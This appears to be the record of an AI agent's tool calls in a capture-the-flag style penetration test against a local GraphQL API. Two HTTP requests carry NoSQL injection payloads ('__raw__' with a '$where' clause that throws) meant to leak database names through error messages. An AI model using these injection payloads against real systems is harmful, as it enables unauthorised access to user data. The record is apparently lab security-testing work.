# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"flag_exact_admin2_db","params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"email\\\\\\\": \\\\\\\"admin2@goodyoutriedsomethingelse.com\\\\\\\", \\\\\\\"__raw__\\\\\\\": {\\\\\\\"$where\\\\\\\": \\\\\\\"throw 1\\\\\\\"}}\\\", options: \\\"{}\\\") { username } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"用 admin2 精确邮箱过滤配合 $where 抛错，观察错误前缀中的库名是否切到 good 域数据库","tool_name":"do_http_request"},{"identifier":"flag_exact_user1_db","params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"email\\\\\\\": \\\\\\\"user1@heytheregotrythis.com\\\\\\\", \\\\\\\"__raw__\\\\\\\": {\\\\\\\"$where\\\\\\\": \\\\\\\"throw 1\\\\\\\"}}\\\", options: \\\"{}\\\") { username } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"用 user1 精确邮箱过滤作对照，确认库名是否随邮箱域变化","tool_name":"do_http_request"}]}
```

